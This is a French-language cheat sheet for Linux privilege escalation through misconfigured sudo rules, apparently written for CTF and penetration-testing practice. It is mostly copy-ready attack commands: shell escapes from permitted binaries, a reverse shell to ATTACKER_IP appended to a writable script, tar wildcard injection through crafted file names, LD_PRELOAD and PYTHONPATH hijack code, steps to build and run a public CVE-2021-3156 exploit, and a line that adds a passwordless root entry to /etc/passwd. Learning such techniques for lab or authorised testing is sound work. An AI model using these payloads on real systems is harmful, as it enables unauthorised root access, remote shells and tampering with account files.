# Sudo Permissions (Linux PrivEsc)

> Vecteur #1 à vérifier : `sudo -l`. Une règle sudo mal configurée donne souvent un root immédiat, sans exploit kernel.

## 1. Énumération

```bash
sudo -l                  # commandes autorisées (LE réflexe)
sudo -V | head -2        # version (CVE possibles)
id                       # groupes (sudo/admin/wheel)
cat /etc/sudoers 2>/dev/null
ls -la /etc/sudoers.d/ 2>/dev/null
```

Questions à se poser :
- Quelle commande est autorisée ? en tant que `root` ou autre user ?
- `NOPASSWD` ? (pas besoin du mot de passe user)
- Y a-t-il des options : `SETENV`, `env_keep`, wildcards, chemin vers un script writable ?
- Le binaire est-il dans GTFOBins ? est-ce un script que je contrôle ?

## 2. Schéma

```
sudo -l
  │
  ├─ binaire connu (vim/find/python/tar/less...) ──> GTFOBins => shell root
  ├─ script/chemin modifiable par moi ─────────────> injecter payload => root
  ├─ wildcard (*) dans la commande ────────────────> injection d'arguments
  ├─ env_keep/SETENV (LD_PRELOAD, PYTHONPATH) ────> hijack lib/module
  ├─ version sudo vulnérable ──────────────────────> CVE (dernier recours)
  └─ commande "safe" mais usage abusif ────────────> lecture fichiers / écriture
```

## 3. Cas A — GTFOBins direct (le plus fréquent en CTF)

### Exemple réel (pattern HTB/THM/PG)
```bash
$ sudo -l
User www-data may run the following commands on host:
    (root) NOPASSWD: /usr/bin/vim
```

Exploitation :
```bash
sudo vim -c ':!/bin/sh'
# ou depuis vim
:set shell=/bin/sh
:shell
```

### Payloads utiles (à adapter à la commande autorisée)
```bash
sudo less /etc/hosts
!/bin/sh

sudo find . -exec /bin/sh \; -quit

sudo awk 'BEGIN {system("/bin/sh")}'

sudo python3 -c 'import os; os.system("/bin/sh")'

sudo perl -e 'exec "/bin/sh";'

sudo env /bin/sh

sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh

sudo ftp
! /bin/sh

sudo man man
!/bin/sh

# nmap interactif (anciennes versions)
sudo nmap --interactive
nmap> !sh

# nmap via script
echo 'os.execute("/bin/sh")' > /tmp/shell.nse
sudo nmap --script=/tmp/shell.nse
```

Référence : https://gtfobins.github.io/ (chercher le binaire + "sudo").

## 4. Cas B — Sudo sur script modifiable

### Exemple réel (pattern HTB *Nibbles*-like)
```bash
$ sudo -l
(root) NOPASSWD: /home/user/monitor.sh
$ ls -la /home/user/monitor.sh
-rwxrwxr-x 1 user user 120 May 10  monitor.sh   # WRITABLE !
```

Exploitation :
```bash
# Option 1: SUID bash
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /home/user/monitor.sh
sudo /home/user/monitor.sh
/tmp/rootbash -p

# Option 2: reverse shell
echo 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' >> /home/user/monitor.sh
sudo /home/user/monitor.sh
```

> `bash -p` est important : sans `-p`, bash drop les privilèges euid.

### Variante : script dans un dossier writable
Même si le script n'est pas writable, si son **dossier parent** l'est :
```bash
mv /opt/backup.sh /opt/backup.sh.bak
echo -e '#!/bin/bash\n/bin/bash -p' > /opt/backup.sh
chmod +x /opt/backup.sh
sudo /opt/backup.sh
```

## 5. Cas C — Wildcard injection

### Exemple réel (cron/sudo avec `tar *`)
Règle/commande :
```bash
(root) NOPASSWD: /usr/bin/tar -czf /tmp/backup.tar.gz *
```
ou cron root exécutant `cd /var/backups && tar -zcf /tmp/backup.tar.gz *`.

Exploitation :
```bash
cd /var/backups
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.sh
chmod +x shell.sh
# Les fichiers dont le nom ressemble à des options tar seront interprétés comme options
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh shell.sh"
sudo /usr/bin/tar -czf /tmp/backup.tar.gz *   # ou attendre cron
/tmp/rootbash -p
```

Autres wildcards dangereux : `rsync`, `chown`, `chmod`, `zip`. Vérifier GTFOBins/GTFOArgs.

## 6. Cas D — LD_PRELOAD / env_keep

### Pré-condition
```bash
$ sudo -l
Matching Defaults entries ... env_keep+=LD_PRELOAD, env_keep+=LD_LIBRARY_PATH
User user may run the following commands:
    (root) NOPASSWD: /usr/sbin/apache2
```

### Exploit
```c
// /tmp/preload.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0,0,0);
    system("/bin/bash -p");
}
```
```bash
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /tmp/preload.c
sudo LD_PRELOAD=/tmp/preload.so /usr/sbin/apache2
```

> Ne marche pas sur les binaires statiquement linkés. Fonctionne quand sudo préserve l'env.

## 7. Cas E — SETENV / PYTHONPATH / library hijack

### Exemple (pattern HTB *Admirer*-like)
```bash
$ sudo -l
(root) SETENV: NOPASSWD: /usr/bin/python3 /opt/scripts/admin.py
```

Si `admin.py` importe une lib (ex: `import shutil`) :
```bash
mkdir -p /tmp/evil
cat > /tmp/evil/shutil.py << 'PY'
import os
os.setuid(0)
os.system('/bin/bash')
PY
sudo PYTHONPATH=/tmp/evil /usr/bin/python3 /opt/scripts/admin.py
```

Autres vecteurs env : `PERL5OPT`, `BASH_ENV`, `PYTHONPATH`, `NODE_OPTIONS` (selon binaire).

## 8. Cas F — CVE sudo (Baron Samedit, CVE-2021-3156)

- **Impact** : heap overflow -> root.
- **Versions vulnérables** : sudo 1.8.2 à 1.8.31p2, 1.9.0 à 1.9.5p1 (avant patch).
- **Check** :
```bash
sudo -V | head -1
# test non destructif (certaines versions) :
sudoedit -s '\'        # si crash/erreur mémoire -> potentiellement vulnérable
```
- **Exploitation** (PoC public, à adapter à la cible) :
```bash
# Exemple: https://github.com/blasty/CVE-2021-3156
git clone https://github.com/blasty/CVE-2021-3156.git
cd CVE-2021-3156 && make
./sudo-hax-me-a-sandwich <target>
# targets listés dans le README (Ubuntu 20.04, Debian 10, etc.)
```

**Prudence** : exploit mémoire = risque crash. Confirmer distro/kernel/libc. Sur pentest réel, préférer une misconfig.

## 9. Cas G — sudo autorise un "éditeur" / "pager" / outil d'admin

Même des commandes qui semblent limitées peuvent être abusées :
```bash
# sudo systemctl -> spawn shell via pager ou via service file
sudo systemctl status apache2
!sh

# sudo journalctl
sudo journalctl
!/bin/sh

# sudo git
sudo git -p help config
!/bin/sh

# sudo tee (écriture fichier arbitraire)
echo 'pwned::0:0::/root:/bin/bash' | sudo tee -a /etc/passwd

# sudo cp/mv (écraser /etc/passwd ou déposer clé SSH)
```

## 10. Erreurs fréquentes

- Oublier de tester la commande **exacte** autorisée (arguments imposés vs libres).
- Ignorer `SETENV` / `env_keep` dans la sortie de `sudo -l`.
- Ne pas vérifier si le chemin cible est writable.
- Lancer un PoC CVE avant d'avoir lu GTFOBins.

## 11. Checklist

```text
[ ] sudo -l (avec et sans mot de passe si connu)
[ ] sudo -V
[ ] La commande est-elle dans GTFOBins ?
[ ] Le script/binaire cible est-il writable ?
[ ] Le dossier parent est-il writable ?
[ ] Wildcards dans la commande ?
[ ] SETENV / env_keep / LD_PRELOAD ?
[ ] Puis-je lire/écrire des fichiers sensibles via la commande autorisée ?
```

## Références
- https://gtfobins.github.io/#+sudo
- https://gtfoargs.github.io/
- https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#sudo-and-suid
